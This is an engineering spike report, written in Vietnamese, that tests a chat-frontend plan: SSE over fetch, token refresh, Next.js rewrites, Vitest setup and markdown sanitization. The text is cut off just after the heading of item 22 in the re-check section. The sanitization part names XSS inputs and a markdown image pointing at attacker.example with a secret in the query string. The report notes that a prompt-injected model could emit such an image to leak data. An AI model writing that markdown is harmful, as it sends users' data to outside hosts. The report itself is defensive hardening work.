# Spike lane frontend (M1g) — kiểm chứng bằng chạy code

Ngày chạy: 2026-12-11. Chỉ đọc plan, không sửa `frontend/`. Mọi code spike nằm ở `<scratch>/spikes/frontend/` (thư mục con `sse/`, `md/`, `nextapp/`, `vt/`, `browser/`). Không dùng MongoDB, Docker hay API key. Mọi server nền đã tắt, tab trình duyệt đã đóng; `git status --porcelain` của worktree vẫn rỗng.

## Phiên bản đã dùng

- Máy: Node v26.4.0, npm 11.18.0 (registry `https://registry.npmjs.org/`).
- Bản đã cài trong repo (đọc qua symlink tới `frontend/node_modules`, chỉ đọc): next 15.5.3, react và react-dom 19.1.0, react-markdown 10.1.0, remark-gfm 4.0.1, rehype-sanitize 6.0.0 (hast-util-sanitize 5.0.2), rehype-highlight 7.0.2, axios 1.12.2, @tanstack/react-query 5.90.7, antd 6.0.0-alpha.3, typescript 5.9.2, @types/node 20.19.15, @types/react 19.1.13, @types/react-dom 19.1.9.
- Cài vào scratch `vt/` theo đúng bản plan ghim (M1g dòng 21): vitest 5.1.2, vite 8.4.2, @vitejs/plugin-react 6.3.1, jsdom 31.1.0, @testing-library/react 16.3.3, @testing-library/dom 10.4.2, @testing-library/user-event 14.6.15, @testing-library/jest-dom 8.0.0, vite-tsconfig-paths 6.1.1; cộng các bản giống repo ở trên (react 19.1.0, react-markdown 10.1.0, antd 6.0.0-alpha.3, next 15.5.3, typescript 5.9.2, axios 1.12.2…). `@types/node`: thử 20.19.15 (bản repo) thì cài lỗi (mục 14), chạy tiếp với **22.20.8**.
- Trình duyệt: Chromium 156.0.8078.129 (pane trình duyệt của Claude desktop).
- Backend giả cho phép thử cookie/CORS: express 4.21.2, cors 2.8.5, cookie-parser 1.4.7 lấy từ `backend/node_modules`, cùng tuỳ chọn với `backend/src/main.ts:9-13` (Nest `enableCors` chỉ là `this.use(cors(options))`, `backend/node_modules/@nestjs/platform-express/adapters/express-adapter.js:137-139`) và cookie của `backend/src/modules/auth/auth.controller.ts:35-46,61-73` (`httpOnly`, `sameSite: 'strict'`).

Tổng: 28 mục — ĐÚNG 22, SAI 5, KHÔNG KIỂM ĐƯỢC 1.

## A. Đọc SSE bằng fetch

### 1. Cách dùng `TextDecoder` — SAI
- Plan: M1g G1 (dòng 31) `TextDecoder('utf-8', {stream: true})`; Task 2 Interfaces (dòng 110) `TextDecoder({stream: true})`.
- Chạy (`sse/client.ts`, server `sse/server.mjs` ghi F6 theo lát 1, 7, 13, 3, 29… byte, 10 lát cắt giữa một ký tự UTF-8):
  `new TextDecoder({ stream: true })` và `new TextDecoder("utf-8", { stream: true })` rồi `d.decode(value)`.
- Kết quả: dạng Task 2 ném `RangeError: The "[object Object]" encoding is not supported` (Node) và `RangeError: Failed to construct 'TextDecoder': The encoding label provided ('[object Object]') is invalid.` (Chromium 156). Dạng G1 không lỗi nhưng `stream` bị bỏ qua: 3/6 khung chứa `U+FFFD`, không còn giống F6.
- Đúng: `const decoder = new TextDecoder('utf-8')`; mỗi chunk `decoder.decode(value, { stream: true })`; hết thân gọi `decoder.decode()` để xả phần đuôi. Cách này cho 6 khung giống hệt F6 qua 112 lần `read()`.

### 2. Lý do không dùng `EventSource`/axios (G1, dòng 31) — ĐÚNG
- Chạy `sse/axios-fetch.mjs`: `axios.post(url, body, { adapter: 'fetch', responseType: 'stream' })` với axios 1.12.2.
- Kết quả: adapter XHR mặc định trên trình duyệt không cho thân theo chunk (như plan nói), nhưng axios 1.12.2 có adapter `fetch` trả `ReadableStream` và khung đến dần (step@22ms … final@2022ms). Có điều `timeout` của axios áp cả lúc đọc thân: `timeout: 1000` → `AxiosError ETIMEDOUT` giữa stream; `axiosClient` của repo đặt `timeout: 100000` (`frontend/src/config/axios.config.ts:6`) nên stream dài hơn 100 s sẽ bị cắt. Giữ quyết định dùng `fetch` thuần là hợp lý.

### 3. POST `fetch` + `credentials: 'include'` + `getReader()` + bộ tách, chunk lệch biên — ĐÚNG
- Chạy: server Node ghi F6 theo lát byte lẻ; client Node (`sse/client.ts`) và Chromium (`browser/index.html`).
- Kết quả: Node đọc đủ 6 khung giống F6. Chromium: 6 khung đến cách nhau ~250 ms đúng như server ghi (`step@12 … final@1269`).

### 4. Luật bộ tách và bốn test của Task 1 (dòng 83, 88-91) — ĐÚNG
- Chạy `sse/parser-cases.ts` và `vt/src/lib/sse.test.ts` (vitest) với một `createSseParser` viết đúng luật ở dòng 83.
- Kết quả: fixture → `step,step,delta,delta,step,final`, `messageId` đúng; tách ở cả 1.509 điểm cắt vẫn ra cùng kết quả; ca CRLF/comment/nhiều `data:` ra đúng như plan; thêm: tách CRLF ở mọi điểm, kể cả giữa `\r` và `\n`, vẫn đúng (luật "chỉ `\n` hoặc `\r\n` kết thúc dòng" giúp điều này); `flush()` bỏ khung dở. Khung `event: future` vẫn ra khỏi bộ tách (7 khung) — việc lọc tên lạ phải nằm ở `streamMessage`, như plan viết.

### 5. Huỷ bằng `AbortController` với fetch thật — ĐÚNG
- Chạy: huỷ sau khung đầu (Node `sse/client.ts` mục D/D2; Chromium kịch bản 5-6).
- Kết quả: promise từ chối với `AbortError` (là `DOMException`), kể cả khi đang chờ trong `reader.read()`; server thấy `close` với `writableFinished=false` sau 2–4 ms (Node) / ngay sau đó (Chromium).

### 6. Test "abort stops reading" với `fetch` giả trả `new Response(new ReadableStream(...))` (Task 2 dòng 112, 123) — SAI
- Plan ngầm cho rằng huỷ `signal` truyền vào `fetch` sẽ dừng việc đọc trong test.
- Chạy: `vt/src/services/chat.service.test.ts` ca "(pitfall)": vòng đọc chỉ truyền `signal` cho `fetch` giả, huỷ sau khung đầu.
- Kết quả: `Response` tự dựng không biết gì về `signal` → vẫn đọc đủ 6 khung. Test của plan chỉ qua khi chính `streamMessage` kiểm `signal`.
- Đúng: trong `streamMessage`, gọi `signal.throwIfAborted()` sau mỗi `read()` **và** trước mỗi `onEvent`; đăng ký `signal.addEventListener('abort', () => reader.cancel(), { once: true })` để nhả `read()` đang chờ. Với cách này ca "abort stops reading" qua (chỉ nhận `step`, từ chối với `AbortError`).

### 7. Stream đứt giữa chừng (Review Focus 1, dòng 52; Task 2 dòng 110) — ĐÚNG, cần thêm một nhánh
- Chạy: server đóng sạch sau hai `delta` (`/incomplete`) và server huỷ socket sau một `delta` (`/reset`), ở Node và Chromium.
- Kết quả: đóng sạch → `read()` trả `done: true`, không có `final` → plan tự sinh `upstream_incomplete`: đúng. Socket bị huỷ → `read()` **từ chối** với `TypeError` (`terminated`, cause `UND_ERR_SOCKET` ở Node; `TypeError: network error` ở Chromium), không phải `done`. Plan chỉ bọc lỗi mạng của lời gọi `fetch`; vòng đọc cũng phải bắt `TypeError` (không do abort) và quy về `error` có `retryable: true`. Danh sách test Task 2 chưa có ca này; thêm `ReadableStream` gọi `controller.error(new TypeError(...))` sau một khung.

### 8. Lỗi mạng trước khi có response → `ApiError(0, 'network_error')` — ĐÚNG
- Kết quả: `TypeError: fetch failed` (Node), `TypeError: Failed to fetch` (Chromium). Nhận dạng bằng `err instanceof TypeError` (và `!signal.aborted`), không so chuỗi message.

## B. 401 → refresh một lần → gửi lại một lần (G3, dòng 33; Task 2 dòng 107, 110, 118-120)

### 9. Refresh dùng chung với endpoint hiện có — ĐÚNG
- Repo: `/auth/refresh` đọc cookie `refreshToken` (`backend/src/modules/auth/auth.controller.ts:52-76`), mỗi user chỉ có một refresh token và bị **thay mới** mỗi lần refresh (`backend/src/modules/auth/auth.service.ts:93-130`, `updateOne … upsert`); token sai/cũ → 400 `Invalid refresh token` (`auth.service.ts:100,104`), không phải 401. Interceptor bỏ qua `/auth/refresh` (`frontend/src/config/axios.config.ts:21-23`) nên refresh hỏng không lặp.
- Chạy Chromium (`browser/index.html`, backend giả xoay token như trên):
  - kịch bản 3: access hết hạn; cùng lúc `axiosClient.get('/me')` và `streamMessage` → `refreshCalls: 1`, `refresh400: 0`, axios 200, stream đủ 6 khung; log server cho thấy request gửi lại mang cookie mới `a2/r2` do XHR refresh đặt.
  - kịch bản 4: cùng tình huống nhưng mỗi bên tự refresh (không dùng chung promise) → `refreshCalls: 2`, `refresh400: 1`, một stream hỏng với 400. Vì backend xoay token, single-flight là bắt buộc, không chỉ là tối ưu.
- Chạy vitest (`chat.service.test.ts`): bảy ca của Task 2 về 401/409/không `final`/khung lạ/chữ Việt cắt giữa byte đều qua; thêm ca "một 401 của axios (adapter giả) và một 401 của stream cùng lúc → `RefreshToken` gọi 1 lần". Vòng import `axios.config.ts → lib/refresh.ts → services/auth.service.ts → axios.config.ts` chạy được (chỉ dùng lúc gọi hàm).

### 10. Refresh hỏng → `/login` (G3; Task 2 dòng 110) — ĐÚNG; lưu ý khi test
- Kết quả: refresh trả 400 → `RefreshToken()` ném `AxiosError` 400 → nhánh catch chạy được. Trong vitest/jsdom 31, `window.location.href = '/login'` chỉ in "Not implemented: navigation to another Document", `href` giữ nguyên `http://localhost:3000/`. Muốn assert thì `vi.stubGlobal('location', { href: '/chat/s1', pathname: '/chat/s1' })` — trong môi trường jsdom của vitest `window === globalThis` và thuộc tính `location` configurable, nên cách này chạy (đã thử).
- Ghi thêm (đọc code backend, chạy offline): thiếu cookie `refreshToken` → Mongoose 8.18.2 giữ `token: undefined` trong filter, driver mongodb 6.18.0 mặc định `ignoreUndefined: false` (`backend/node_modules/mongodb/lib/cmap/commands.js:57-58`) nên gửi `token: null` → không khớp → 400. Không có lỗ đăng nhập hộ; `backend/src` không đặt `ignoreUndefined`.

### 11. Gọi chéo cổng localhost: cookie vẫn đi, CORS đã bật `credentials` (G2, dòng 32) — ĐÚNG
- Chạy Chromium: trang ở `http://localhost:47814`, API ở `http://localhost:47815`, cookie `HttpOnly; SameSite=Strict`; preflight `OPTIONS` (curl) trả `Access-Control-Allow-Origin: http://localhost:47814`, `Access-Control-Allow-Credentials: true`, `Access-Control-Allow-Methods: GET,HEAD,PUT,PATCH,POST,DELETE`, `Access-Control-Allow-Headers: content-type`.
- Kết quả: POST stream có `Content-Type: application/json` qua preflight; cookie đi kèm cả lời gọi axios lẫn `fetch(…, {credentials:'include'})`; JS không đọc được cookie (`document.cookie` không chứa `accessToken`). Chỉ thử Chromium; Firefox/Safari chưa thử. `FRONTEND_URL` phải trùng đúng origin: mở `http://127.0.0.1:3000` thay cho `http://localhost:3000` sẽ khác origin và khác host cookie.

## C. Next.js rewrites và SSE

### 12. Rewrites của Next 15.5.3 có gom SSE không (G2 dòng 32 "(chưa kiểm chứng)"; Self-review dòng 257 X2; `maps/tech.md:208`) — ĐÚNG (không gom), với điều kiện
- Chạy: app tối thiểu `nextapp/` (symlink `frontend/node_modules`), `rewrites: [{ source: '/api/:path*', destination: 'http://127.0.0.1:47811/:path*' }]`, đo thời điểm khung đến (`sse/timing.ts`), cả `next dev` và `next build && next start`.
- Kết quả:
  - Upstream gửi header như M1f F3 (`Cache-Control: no-cache, no-transform`, `X-Accel-Buffering: no`): khung đến từng cái (direct `step@20 … final@2022`; qua `next dev` `step@72 … final@2075`; qua `next start` `step@18 … final@2020`), không nén (`content-encoding` null), huỷ phía client làm upstream `close` sau ~4 ms (dev và start).
  - Upstream chỉ gửi `Content-Type: text/event-stream`: cả `next dev` lẫn `next start` trả `content-encoding: gzip` và **gom toàn bộ** — sáu khung cùng đến ở ~2.430 ms.
  - Nguồn: `frontend/node_modules/next/dist/server/lib/router-server.js:108-111,197-200` gắn `compression()` cho mọi request (cả rewrite) trừ khi `compress: false`; thư viện `compression` bỏ qua response có `Cache-Control: no-transform`.
- Hệ quả: M1 không dùng rewrite (G2) nên không ảnh hưởng; khi M6 chuyển sang proxy cùng origin, chỉ cần giữ `no-transform` ở NestJS (hoặc đặt `compress: false`).

## D. Bộ test (Vitest/jsdom) và kiểu

### 13. Bản, giấy phép, engines, peer của dependency dev mới (dòng 21) — ĐÚNG
- Chạy: `npm view <pkg>@<ver> version license engines peerDependencies`.
- Kết quả: khớp plan (MIT; vitest node `^22.12.0 || ^24.0.0 || >=26.0.0`; vite `^20.19.0 || >=22.12.0`; jsdom `^22.22.2 || ^24.15.0 || >=26.0.0`; plugin-react peer `vite ^8.0.0`; jest-dom 8.0.0 peer `vitest >=5 <6`, `@testing-library/dom >=10 <11`, engines node `>=22`).

### 14. "Giữ `@types/node ^20`" và lệnh cài của Task 1 Step 1 (dòng 21, 86) — SAI
- Chạy: dự án scratch có `@types/node` 20.19.15 (bản repo), chạy nguyên lệnh `npm install -D vitest@5.1.2 vite@8.4.2 … vite-tsconfig-paths@6.1.1`.
- Kết quả: `ERESOLVE … Could not resolve dependency: peerOptional @types/node@"^22.0.0 || >=24.0.0" from vitest@5.1.2`. npm 11 vẫn kiểm peer tuỳ chọn khi gói đó có trong cây; `^20` không bao giờ thoả.
- Đúng: thêm `@types/node@^22` vào cùng lệnh (khớp Node 22 của CI). Cài thành công (`@types/node@22.20.8`), `npm ls react` chỉ còn `19.1.0`. Không dùng `--legacy-peer-deps`.

### 15. jest-dom 8.0.0 có subpath `/vitest` (Task 1 dòng 82, ghi "(chưa kiểm chứng)") — ĐÚNG
- Chạy: `npm view @testing-library/jest-dom@8.0.0 exports`; `import "@testing-library/jest-dom/vitest"` trong `vt/src/test/setup.ts`.
- Kết quả: `exports["./vitest"]` có `types: ./types/vitest.d.ts`; matcher (`toBeInTheDocument`, `toHaveAttribute`) chạy và có kiểu trong `tsc`.

### 16. "Polyfill `window.matchMedia` (antd cần, jsdom không có)" (Task 1 dòng 82) — SAI
- Chạy: `new JSDOM('').window.matchMedia('(min-width: 1px)')` với jsdom 31.1.0.
- Kết quả: có sẵn, trả `MediaQueryList` (`matches`, `addEventListener`, `addListener`); nguồn `vt/node_modules/jsdom/lib/jsdom/browser/Window.js:908`. Polyfill không cần (để cũng không hỏng, test vẫn qua). `ResizeObserver`, `fetch`, `Response`, `ReadableStream` không có trong jsdom thuần nhưng môi trường jsdom của vitest dùng bản của Node (mục 18).

### 17. Khuôn `vitest.config.mts` với `vite-tsconfig-paths` (Task 1 dòng 81) — ĐÚNG
- Kết quả: chạy được; vitest in lời nhắc "Vite now supports tsconfig paths resolution natively via the resolve.tsconfigPaths option", npm báo `tsconfck@3.1.6` (phụ thuộc của plugin) deprecated. Đã thử `resolve: { tsconfigPaths: true }` không có plugin (`vt/vitest.builtin-paths.config.mts`, khai báo ở `vite/dist/node/index.d.ts:2687`): cùng 32/32 test qua. `vitest.config.mts` không nằm trong `include` của tsconfig (`**/*.ts` không khớp `.mts`) nên `tsc --noEmit` không kiểm file này.

### 18. Cơ chế test của Task 2 trong jsdom (dòng 112) — ĐÚNG
- Chạy: `vi.stubGlobal('fetch', vi.fn())`, thân `new Response(new ReadableStream(...))` cắt 7 byte, `vi.mock('@/services/auth.service', () => ({ RefreshToken: vi.fn() }))` qua alias `@/`.
- Kết quả: `Response`/`ReadableStream`/`TextDecoder` dùng chung được trong môi trường jsdom của vitest (không gặp lỗi khác realm của `Uint8Array`); alias trong `vi.mock` được resolve; toàn bộ ca Task 2 qua (`vt/src/services/chat.service.test.ts`, 18 ca).

### 19. `npx tsc --noEmit` sạch và `npm run build` vẫn qua khi có test (Task 1 Step 5, Task 5 Step 4) — ĐÚNG, với hai điều kiện
- Chạy trong `vt/` (tsconfig chép từ `frontend/tsconfig.json`, thêm `next-env.d.ts` của repo, `src/app/page.tsx`): `npx tsc --noEmit` → exit 0; `next build` → thành công, kiểu của file test được kiểm cùng.
- Điều kiện: (a) `@types/node@^22` (mục 14); (b) nếu đọc fixture bằng `import f from '…/chat-stream.sse?raw'` thì `tsc` báo `TS2307` cho tới khi có `/// <reference types="vite/client" />` (đặt ở `src/test/vite-env.d.ts`; không xung đột với `next/image-types/global` vì `skipLibCheck: true`). Cách không cần khai báo thêm: `readFileSync('src/test/fixtures/chat-stream.sse', 'utf8')` (vitest chạy với cwd là gốc dự án) — đã dùng ở `vt/src/lib/sse.test.ts`.

## E. Markdown, trích dẫn, sanitize (Task 4; G9 dòng 39)

### 20. Thứ tự `rehype-sanitize` rồi `rehype-highlight` (G9) — ĐÚNG
- Chạy `md/render.mjs` (render bằng `react-dom/server` `renderToStaticMarkup`).
- Kết quả: sanitize → highlight giữ `class="hljs language-c"` và các `span.hljs-*`; đảo thứ tự thì còn `language-c` nhưng mất hết lớp `hljs-*` (schema chỉ cho `code.className` khớp `/^language-./`, `hast-util-sanitize/lib/schema.js:37`).

### 21. Schema mặc định của `rehype-sanitize` vẫn hiện dấu trích dẫn K10 (`\[([psbf]\d{1,4})\]`) — ĐÚNG, có giới hạn
- Kết quả: để nguyên trong markdown, `[s7]` đi qua sanitize dưới dạng chữ (`[s7]` không có định nghĩa link nên remark giữ là text). Nếu biến dấu thành phần tử **trước** sanitize (remark plugin hoặc rehype plugin đặt trước), schema mặc định xoá thuộc tính: `<sup data-cite="1">` thành `<sup>` (không còn bấm được); `button` không có trong `tagNames`. Muốn giữ thì hoặc mở rộng schema (`attributes.sup: ['dataCite']`, đã thử, giữ được), hoặc — gọn hơn — chạy plugin trích dẫn **sau** sanitize.

### 22. `splitCitationMarkers(answer, citations)` trên cả câu trả lời rồi render từng phần chữ (Task 4 dòng 162, 165) — SAI
- Plan: `AnswerPart[]` gồm `text`/`cite`; "khi không stream: thay dấu `[ref]` bằng nút số `[n]`"; `<AnswerMarkdown text>` render markdown — cách ghép tự nhiên là render mỗi phần `text` qua `AnswerMarkdown`.
- Kết quả trên `final.answer` của F6: ba `<p>` riêng, dấu "." đứng một mình một đoạn, nút `[1]` nằm giữa các khối. Trên danh sách `1. … [s7]\n2. … [p2]`: tách thành hai `<ol>` (cái sau `start="2"`). Dấu trong inline code `` `x[s7]` `` bị cắt làm hỏng code.
- Đúng: giữ hàm thuần `splitCitationMarkers` nhưng áp cho **từng nút text của cây hast**, trong một rehype plugin đặt sau `rehypeSanitize` và trước `rehypeHighlight`, bỏ qua nút nằm trong `code`/`pre`; dấu khớp → phần tử (ví dụ `sup` có `dataCite`), `components.sup` đổi thành nút mở `CitationSheet`. Đã thử bằng RTL (`vt/src/components/AnswerMarkdown.test.tsx`): F6 ra một `<p>` với hai nút `[1]`, bấm gọi `onCite(1)`, `[s7]` không còn trong chữ; `` `x[s7]` `` giữ nguyên. Plugin tự viết vòng duyệt (`unist-util-visit` chỉ có trong cây phụ thuộc gián tiếp, không khai trong `frontend/package.json`).

### 23. Test XSS của Task 4 (dòng 171) — ĐÚNG, nhưng yếu, và còn lỗ ảnh
- Kết quả: với đúng chuỗi của plan, kết quả render **rỗng**: cả dòng bắt đầu bằng `<script>` là một khối HTML, sanitize bỏ nút `raw`, nên link `javascript:` không bao giờ được parse — test qua mà không kiểm đường link. Tách thành từng đoạn thì từng đường đều an toàn: `script`/`img` thô bị bỏ, `[x](javascript:…)` → `href` rỗng (`defaultUrlTransform`, `react-markdown/lib/index.js:124,421`) rồi bị `components.a` đổi thành `span`.
- Lỗ chưa có trong plan: ảnh markdown `![p](https://attacker.example/p.png?q=secret)` render thành `<img src=…>` (schema cho `src` http/https) và React 19 còn chèn `<link rel="preload" as="image">` — model bị prompt injection có thể làm trình duyệt gọi ra ngoài. `disallowedElements={['img']}` hoặc `components.img` trả `alt` chặn được (đã thử).

### 24. `components.a` chỉ cho `http:`/`https:`, mở tab mới `rel="noopener noreferrer"` (Task 4 dòng 164) — ĐÚNG
- Kết quả: `[ok](https://example.com)` → `<a target="_blank" rel="noopener noreferrer">`; `[rel](/x)`, autolink `<javascript:…>` → `span`; `www.example.com` (GFM autolink) → link `http://www.example.com`.

## F. Dashboard và khác

### 25. `refetchInterval` dạng hàm (G12, dòng 42) — ĐÚNG
- Nguồn: `frontend/node_modules/@tanstack/query-core/build/modern/hydration-CeGZtiZv.d.ts:670`: `refetchInterval?: number | false | ((query: Query<…>) => number | false | undefined)`. Hàm nhận `query`, không nhận `data`: helper `specVersionsRefetchInterval(data)` của Task 7 (dòng 236) phải được gọi qua `(query) => specVersionsRefetchInterval(query.state.data)`.

### 26. antd 6.0.0-alpha.3 trong jsdom cho các component M1g dùng (G18, dòng 48) — ĐÚNG (trừ `Form` chưa thử)
- Chạy `vt/src/components/antd.test.tsx`, `antd-upload.test.tsx`: `Table` + `Tag` + `Spin`, `Drawer open` + `Select mode="tags"`, `Upload` với `beforeUpload` trả `Upload.LIST_IGNORE` (danh sách rỗng, `customRequest` không gọi) và file hợp lệ (`customRequest` nhận đúng file), `Modal.confirm` hiện trong `document.body`. Không có lỗi `ResizeObserver`. Lưu ý: hai lần `userEvent.upload` liên tiếp trên cùng input trong một test thì lần hai không tới `customRequest`; tách render hoặc dùng `fireEvent.change(input, { target: { files: [...] } })`.

### 27. `@ai-sdk/react@4.0.199` không nhận react 19.1.0 (dòng 22) — ĐÚNG
- `npm view` → peer `react: ^18 || ~19.0.1 || ~19.1.2 || ^19.2.1`; `semver.satisfies('19.1.0', …) === false`.

### 28. Component shadcn `message-scroller message bubble marker trace code-block` (Global Constraints dòng 20, Task 4 Step 1) — KHÔNG KIỂM ĐƯỢC
- Lý do: CLI tải từ registry của ui.shadcn.com (không phải npm) và plan yêu cầu hỏi chủ repo trước khi chạy; lane này không được phép. Tên export thật phải đọc sau khi CLI sinh file, như Task 4 Step 1 đã ghi.

## Ngoài phạm vi nhưng nên biết
- `npm install next@15.5.3` in cảnh báo: "This version has a security vulnerability … https://nextjs.org/blog/CVE-2025-66478". Repo ghim `next 15.5.3` (`frontend/package.json:30`) với App Router. Chủ repo nên xem trang đó; M1g không đổi bản Next.

## Chỉ dẫn cho implementer

```ts
// Task 1 Step 1 — thêm @types/node@^22, nếu không npm báo ERESOLVE
// npm install -D vitest@5.1.2 vite@8.4.2 @vitejs/plugin-react@6.3.1 jsdom@31.1.0 \
//   @testing-library/react@16.3.3 @testing-library/dom@10.4.2 @testing-library/user-event@14.6.15 \
//   @testing-library/jest-dom@8.0.0 @types/node@^22
// (vite-tsconfig-paths tuỳ chọn: Vite 8 có sẵn resolve.tsconfigPaths)

// vitest.config.mts
export default defineConfig({
  plugins: [react()],
  resolve: { tsconfigPaths: true },
  test: { environment: 'jsdom', setupFiles: ['./src/test/setup.ts'], include: ['src/**/*.test.{ts,tsx}'] },
});

// src/test/setup.ts — jsdom 31 đã có matchMedia
import '@testing-library/jest-dom/vitest';
import { cleanup } from '@testing-library/react';
import { afterEach } from 'vitest';
afterEach(() => cleanup());

// đọc fixture trong test, không cần vite/client types
const f = readFileSync('src/test/fixtures/chat-stream.sse', 'utf8');
```

```ts
// streamMessage — đọc thân
const reader = res.body!.getReader();
const onAbort = () => void reader.cancel().catch(() => {});
signal.addEventListener('abort', onAbort, { once: true });
const decoder = new TextDecoder('utf-8');          // không truyền { stream } vào constructor
const parser = createSseParser();
let terminal = false;
const emit = (text: string) => {
  for (const f of parser.push(text)) {
    signal.throwIfAborted();                        // Response giả trong test không tự dừng
    if (!KNOWN_EVENTS.has(f.event)) continue;       // K1: tên lạ bỏ qua
    const e = { event: f.event, data: JSON.parse(f.data) } as ChatStreamEvent;
    if (e.event === 'final' || e.event === 'error') terminal = true;
    onEvent(e);
  }
};
try {
  for (;;) {
    let r: ReadableStreamReadResult<Uint8Array>;
    try { r = await reader.read(); }
    catch (err) { if (signal.aborted) throw signal.reason; break; } // socket đứt: TypeError, không phải done
    signal.throwIfAborted();
    if (r.done) break;
    emit(decoder.decode(r.value, { stream: true }));
  }
  emit(decoder.decode());                           // xả byte còn giữ
} finally { signal.removeEventListener('abort', onAbort); }
if (!terminal) onEvent({ event: 'error', data: { code: 'upstream_incomplete', message: '', retryable: true } });

// lỗi trước response
catch (err) { if (signal.aborted) throw signal.reason; throw new ApiError(0, 'network_error'); } // err là TypeError
```

```ts
// src/lib/refresh.ts — bắt buộc dùng chung cho axios và fetch: backend xoay refresh token,
// hai refresh song song thì cái sau nhận 400 và đá người dùng ra /login
let inflight: Promise<void> | null = null;
export function refreshAccessToken(): Promise<void> {
  inflight ??= RefreshToken().then(() => undefined).finally(() => { inflight = null; });
  return inflight;
}
// test redirect trong jsdom: vi.stubGlobal('location', { href: '/chat/s1', pathname: '/chat/s1' })
```

```tsx
// AnswerMarkdown — trích dẫn chèn SAU sanitize, áp splitCitationMarkers cho từng nút text (bỏ code/pre)
<Markdown
  remarkPlugins={[remarkGfm]}
  rehypePlugins={[rehypeSanitize, rehypeCitations(citations), rehypeHighlight]}
  disallowedElements={['img']}                      // chặn ảnh ngoài do model viết
  components={{
    a: ({ href, children }) => href && /^https?:\/\//i.test(href)
      ? <a href={href} target="_blank" rel="noopener noreferrer">{children}</a> : <span>{children}</span>,
    sup: ({ node, children }) => node?.properties?.dataCite
      ? <button type="button" onClick={() => openCitation(Number(node.properties.dataCite))}>{children}</button>
      : <sup>{children}</sup>,
  }}
>{text}</Markdown>
// Test XSS: đặt <script>, [x](javascript:…), <img …>, ![p](https://…) ở các đoạn riêng (cách nhau "\n\n"),
// nếu không cả dòng là một khối HTML và test qua mà không kiểm gì.
```

```ts
// G12
useQuery({ ...specVersionsQueryOptions(id), refetchInterval: (query) => specVersionsRefetchInterval(query.state.data) });
// Task 7: beforeUpload trả Upload.LIST_IGNORE khi validateSpecFile báo lỗi để file không vào danh sách
```

- M6 (proxy cùng origin): Next rewrites 15.5.3 chuyển SSE từng khung và truyền huỷ lên upstream **chỉ khi** NestJS gửi `Cache-Control: no-cache, no-transform` (M1f F3); thiếu `no-transform` thì `compression()` của Next (`router-server.js:108-111,197-200`) gzip và gom cả stream.
- Dev: mở frontend đúng origin trong `FRONTEND_URL` (`http://localhost:3000`, không phải `127.0.0.1:3000`), nếu không CORS và cookie đều hỏng.

## Kiểm tra lại

Người kiểm độc lập, chạy lại 2026-12-11 trong `<scratch>/spikes/check-frontend/` (cài mới, không dùng lại `vt/` của spike). Bản: Node v26.4.0, npm 11.18.0 (thêm npm 10.9.11 qua `npx -y npm@10` cho mục 14, cùng dòng npm của Node 22 trên CI), vitest 5.1.2, vite 8.4.2, @vitejs/plugin-react 6.3.1, jsdom 31.1.0, @testing-library/react 16.3.3, @testing-library/dom 10.4.2, react và react-dom 19.1.0, react-markdown 10.1.0, remark-gfm 4.0.1, rehype-sanitize 6.0.0 (hast-util-sanitize 5.0.2), rehype-highlight 7.0.2, typescript 5.9.2, @types/node 22.20.8. F6 lấy nguyên văn từ `index.md:289-306`. Không dùng MongoDB, Docker, API key; không chạy server nền.

Chọn ba mục mà sai thì tốn công implementer nhất: mục 14 (chặn ngay Task 1 Step 1), mục 6 (đổi cả cài đặt lẫn test của `streamMessage`), mục 22 (đổi kiến trúc `AnswerMarkdown` của Task 4). Thêm kiểm nhanh hai mục SAI còn lại (1, 16).

### Mục 14 (`@types/node ^20` + lệnh cài Task 1 Step 1) — XÁC NHẬN
- Chạy: chép `frontend/package.json` và `frontend/package-lock.json` của repo (lock có `@types/node` 20.19.15, `package-lock.json:3888-3890`) vào `check-frontend/eresolve/`, chạy đúng lệnh ở M1g dòng 86 với `--package-lock-only --ignore-scripts`.
- Kết quả: npm 11.18.0 và npm 10.9.11 đều báo `ERESOLVE could not resolve … Could not resolve dependency: peerOptional @types/node@"^22.0.0 || >=24.0.0" from vitest@5.1.2`. `npm view vitest@5.1.2 peerDependenciesMeta` đúng là `optional: true`, nhưng peer tuỳ chọn vẫn bị kiểm khi gói đã có trong cây (ở đây `@types/node@^20` từ gốc dự án). Lý do plan đưa ra ở dòng 21 là sai.
- Thêm `@types/node@^22` vào cùng lệnh: thành công, `package.json` ghi `"@types/node": "^22.20.8"`, lock chỉ có `node_modules/react@19.1.0`, vitest 5.1.2, jsdom 31.1.0.

### Mục 6 (test "abort stops reading" với `Response` giả) — XÁC NHẬN, và rộng hơn spike nói
- Chạy `check-frontend/vt/src/abort.test.ts` (vitest, `// @vitest-environment jsdom`): `vi.stubGlobal('fetch', vi.fn(async (_u, init) => new Response(stream)))`, huỷ `AbortController` ngay trong `onEvent` của khung đầu. So hai cách đọc: `naive` (chỉ truyền `signal` cho `fetch`, đúng như Task 2 dòng 110 mô tả) và `fixed` (cách của spike: `reader.cancel()` khi abort, `signal.throwIfAborted()` sau mỗi `read()` và trước mỗi `onEvent`). Ba kiểu chia thân: cả thân một chunk, mỗi khung một chunk, lát 7 byte; và hai kiểu `fetch` giả: bỏ qua `signal`, hoặc có gọi `controller.error(signal.reason)` khi abort.
- Kết quả:
  - `naive` + giả bỏ qua `signal`: cả ba kiểu chia → `step,step,delta,delta,step,final`, promise **resolve**. Đúng như spike.
  - `naive` + giả có nghe `signal`: chia theo khung hoặc 7 byte → chỉ `step`, từ chối `AbortError`; nhưng **cả thân một chunk → vẫn đủ 6 khung, resolve**. Nghĩa là dù `fetch` thật có huỷ stream, các khung đã nằm chung một chunk mạng vẫn được phát sau khi người dùng bấm dừng. Lỗi này có ở trình duyệt thật, không chỉ trong test; kiểm `signal` trước mỗi `onEvent` là bắt buộc.
  - `fixed`: cả sáu tổ hợp → chỉ `step`, từ chối với `name === 'AbortError'`.
- Phát hiện thêm (`check-frontend/vt/src/domex.test.ts`): trong môi trường jsdom của vitest, `AbortController` là của jsdom (`AbortController === window.AbortController`), `signal.reason` là `DOMException` của jsdom, **không** phải `globalThis.DOMException`: `reason instanceof DOMException === false`, và `await expect(p).rejects.toBeInstanceOf(DOMException)` FAIL. Test phải viết `await expect(p).rejects.toMatchObject({ name: 'AbortError' })`; code cũng không nên nhận dạng abort bằng `instanceof DOMException` (dùng `signal.aborted` hoặc `err.name === 'AbortError'`). `signal.throwIfAborted` có sẵn (`typeof === 'function'`).

### Mục 22 (`splitCitationMarkers` trên cả câu trả lời rồi render từng phần) — XÁC NHẬN
